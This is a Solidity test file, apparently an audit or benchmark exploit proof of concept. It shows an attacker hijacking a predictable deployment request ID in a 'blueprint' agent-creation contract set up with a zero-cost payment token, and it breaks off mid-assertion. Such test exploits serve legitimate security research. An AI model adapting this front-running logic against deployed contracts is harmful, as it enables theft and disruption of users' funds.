// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";

contract Exploit_509_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address victim = vm.addr(0xBEEF);
        address attacker = vm.addr(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Admin configures a zero-cost payment token.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        bytes32 proj = keccak256("zero-cost-slot-project");
        string memory prop1 = "proposal-one";
        string memory prop2 = "proposal-two";
        string memory url = "server";
        bytes4 sel = bytes4(keccak256("createAgentWithToken(bytes32,string,address,string,address)"));

        bytes memory dataBefore = abi.encodeWithSelector(
            sel, proj, prop1, address(0), url, address(mockToken)
        );
        vm.startPrank(victim);
        bool okBefore = _probe("zeroCostSlot", address(blueprint), dataBefore);
        vm.stopPrank();
        assertTrue(okBefore, "initial zero-cost agent creation failed");

        bytes32 requestID = keccak256(
            abi.encodePacked(block.timestamp, victim, prop1, block.chainid, proj, uint256(0))
        );

        vm.prank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(proj, requestID);
        assertTrue(accepted, "worker pickup failed");
        (, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorker, attacker, "worker not recorded");

        bytes memory dataAfter = abi.encodeWithSelector(
            sel, proj, prop2, address(0), url, address(mockToken)
        );
        vm.startPrank(victim);
        bool okAfter = _probe("zeroCostSlot", address(blueprint), dataAfter);
        vm.stopPrank();
        assertFalse(